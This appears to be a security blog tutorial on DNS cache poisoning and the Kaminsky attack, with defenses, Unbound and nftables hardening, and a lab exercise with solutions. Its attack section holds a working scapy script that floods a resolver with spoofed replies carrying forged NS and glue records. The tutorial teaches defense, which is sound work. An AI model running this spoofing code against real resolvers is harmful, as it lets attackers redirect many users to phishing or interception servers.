---
title: "DNS cache poisoning and the Kaminsky attack: poisoning the resolver"
description: "How an off-path attacker guesses the TXID and source port to poison a resolver cache, why the Kaminsky attack makes it repeatable, and how to defend with randomization, DNS cookies, 0x20, and DNSSEC, with a lab and solution."
slug: "dns-cache-poisoning-kaminsky"
date: 2026-12-22T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - DNS Security
    - Attacks
    - Hardening
    - Linux
keywords:
    - DNS cache poisoning
    - Kaminsky
    - TXID
    - source port randomization
    - DNS cookies
    - 0x20
    - Unbound
image: "cover-en.jpg"
toc: true
math: true
links:
  - title: "RFC 5452 - Measures for Making DNS More Resilient against Forged Answers"
    description: "Standard countermeasures against spoofing: random port, TXID, 0x20, and answer validation."
    website: https://www.rfc-editor.org/rfc/rfc5452
  - title: "RFC 7873 - Domain Name System (DNS) Cookies"
    description: "EDNS(0) client/server cookie mechanism against off-path spoofing."
    website: https://www.rfc-editor.org/rfc/rfc7873
  - title: "RFC 4033 - DNS Security Introduction and Requirements"
    description: "The DNSSEC model that makes data origin verifiable, not just the transport."
    website: https://www.rfc-editor.org/rfc/rfc4033
---

## Why it matters

A recursive resolver answers hundreds or thousands of clients and **caches** what it learns. If an
attacker gets even a single forged reply accepted, every user on that resolver gets sent to the wrong
IP for the entire TTL: seamless phishing, interception, malware through software updates. You do not
even need to sit on the network path: sending UDP packets with a spoofed source IP (*off-path*) is
enough.

In 2008 Dan Kaminsky showed that the attack could be repeated at will, without waiting for the TTL to
expire. That is why every resolver today randomizes its source port, and why [DNSSEC and DoH]({{< relref "post/dns-security-dnssec-doh" >}})
are not a luxury. This topic connects to [DNS rebinding]({{< relref "post/dns-rebinding-attacks" >}})
and [RPZ]({{< relref "post/dns-rpz-sinkholing" >}}), which work instead on what the resolver *already*
resolves.

## How it works

A DNS reply over UDP is accepted if these match: destination IP and port (the query's source port),
the 16-bit **TXID**, the question, and the IP of the server queried. The only "authentication" is
therefore a secret of roughly $16 + 16 = 32$ bits.

```mermaid
sequenceDiagram
    participant A as Attacker
    participant R as Resolver
    participant N as Authoritative NS (example.com)
    A->>R: query random-1234.example.com
    R->>N: query (TXID x, port p)
    A-->>R: flood of forged replies (guessed TXID/port)<br/>with NS and glue for example.com
    N->>R: real reply (too late?)
    R->>R: if a forged reply matches: cache poisoned
```

Kaminsky's insight: instead of asking for `www.example.com` (which, if already cached, generates no
outbound query), the attacker asks for **nonexistent** names (`a1.example.com`, `a2.example.com`,
...). Every query starts a fresh race, and the forged reply carries not only the answer for that
name, but also an NS record with glue pointing to the attacker's server in the *authority/additional*
section. If it wins, the whole domain is poisoned, not just one hostname.

The odds of winning depend on the search space. With $k$ forged replies per race and only the TXID to
guess ($2^{16}$ values):

$$P(N) = 1-\left(1-\frac{k}{2^{16}}\right)^{N}$$

With $k=100$ and $N=1000$ races you get $P \approx 78\%$, in a few seconds. With a random source port
(roughly $6\cdot 10^4$ usable ports) the space jumps to $\approx 4\cdot 10^9$ and, for the same $k$
and $N$, $P \approx 2{,}4\cdot 10^{-5}$: you now need millions of races, noisy and expensive.

## The attack

The classic lab uses `scapy` against a test resolver (never against someone else's systems). A race
with a guessed TXID looks like this:

```python
from scapy.all import *

target, ns = "10.0.0.2", "10.0.0.53"      # resolver, legitimate NS
qname = "a1234.example.com."
for txid in range(0, 65536, 655):          # k ~ 100 guesses
    pkt = (IP(src=ns, dst=target) /
           UDP(sport=53, dport=33333) /
           DNS(id=txid, qr=1, aa=1, qd=DNSQR(qname=qname),
               an=DNSRR(rrname=qname, rdata="192.0.2.66"),
               ns=DNSRR(rrname="example.com.", type="NS",
                        rdata="ns.evil.test."),
               ar=DNSRR(rrname="ns.evil.test.", rdata="192.0.2.66")))
    send(pkt, verbose=0)
```

Against a resolver with a fixed port (`dport=33333`) this works in seconds; against a modern one the
port changes on every query and the flood is useless. To check the state of a resolver:

```bash
# is port and TXID randomization adequate?
dig +short porttest.dns-oarc.net TXT
# watch outgoing queries: ports must all be different
tcpdump -ni eth0 'udp and dst port 53' -c 20
```

## The defense

Defenses stack. First is **randomizing the source port** and TXID on every query (RFC 5452), across
multiple sockets with no reuse. Second is **case randomization (0x20)**: the resolver sends the query
name with random upper/lowercase letters, `eXaMpLe.cOm`, and the authoritative server echoes it back
identically; a blind forged reply has to guess that pattern too, adding roughly one bit per letter.
Third, **DNS cookies** (RFC 7873) bind the reply to a cookie exchanged with the server. Fourth,
tighten the environment: no open recursion, and **bailiwick checking** to drop out-of-zone records.

```yaml {hl_lines=[3,4,5,8,9,10]}
# /etc/unbound/unbound.conf
server:
    use-caps-for-id: yes          # 0x20
    harden-glue: yes
    harden-referral-path: yes
    outgoing-port-avoid: "0-1023"
    outgoing-range: 4096          # many source ports
    unwanted-reply-threshold: 10000000   # active defense: flush the cache
    harden-dnssec-stripped: yes
    module-config: "validator iterator"
    auto-trust-anchor-file: "/var/lib/unbound/root.key"
```

The definitive defense remains **DNSSEC**: a forged reply has no valid signature, and a validating
resolver drops it regardless of TXID and port. You should also shut down reflection/abuse: allow
recursion only for internal clients and apply rate limits.

```bash {hl_lines=[4,5]}
table inet filter {
  chain input {
    type filter hook input priority 0; policy accept;
    iifname "eth0" udp dport 53 ip saddr != 10.0.0.0/8 drop
    iifname "eth0" tcp dport 53 ip saddr != 10.0.0.0/8 drop
    iifname "eth0" ct state established,related accept
  }
}
```

On the detection side, watch for spikes in replies with mismatched TXIDs (Unbound's `unwanted replies`
counter) and, with an [IDS]({{< relref "post/ids-ips-suricata" >}}), bursts of DNS replies from
authoritative IPs that never received a query.

## Lab

On an isolated network, set up two resolvers: an older one with `query-source port 33333` and an
Unbound instance configured as above, plus an attacker VM with `scapy`.

1. Against the fixed-port resolver, with $k=100$, how many races $N$ does it take to reach $P \ge 50\%$?
2. With a randomized port (roughly 64,500 ports) and only TXID+port, what is $P$ for $N=10^6$ and $k=100$?
3. Which Unbound setting rejects a reply whose *additional* section is outside the queried zone?
4. Why does DNSSEC protect you even if both TXID and port are guessed?

{{< rawhtml >}}
<details><summary>Solution</summary>
<p><strong>1.</strong> Solve $1-(1-100/65536)^N \ge 0{,}5$, which gives $N \ge \ln 0{,}5/\ln(1-0{,}001526) \approx 454$ races.</p>
<p><strong>2.</strong> The search space is $65536\cdot 64500 \approx 4{,}2\cdot 10^9$; per race $p \approx 2{,}4\cdot 10^{-8}$, so $P \approx 1-e^{-N p} \approx 2{,}4\%$ for $N=10^6$. With 0x20 enabled, the space grows even further.</p>
<p><strong>3.</strong> <code>harden-glue: yes</code> and <code>harden-referral-path: yes</code> (bailiwick): out-of-zone glue records are ignored.</p>
<p><strong>4.</strong> Because the answer must be <em>signed</em> with the zone's key (chain of trust up to the root): an attacker can guess the transport fields, but cannot forge a valid RRSIG, so the validating resolver returns SERVFAIL.</p>
</details>
{{< /rawhtml >}}

## Conclusion

The Kaminsky attack proved that 32 bits of secret are not enough when guesses are free and repeatable.
Random ports and TXIDs, 0x20, cookies, and bailiwick checks raise the cost of the attack by many
orders of magnitude; DNSSEC eliminates it at the root, moving trust from the packet to the signature.
Treat your resolver as critical infrastructure: closed to outsiders, validating, and monitored.

**Next in the series:** [DNS RPZ and sinkholing]({{< relref "post/dns-rpz-sinkholing" >}}) · [Back to the roadmap]({{< relref "post/network-security-roadmap" >}})
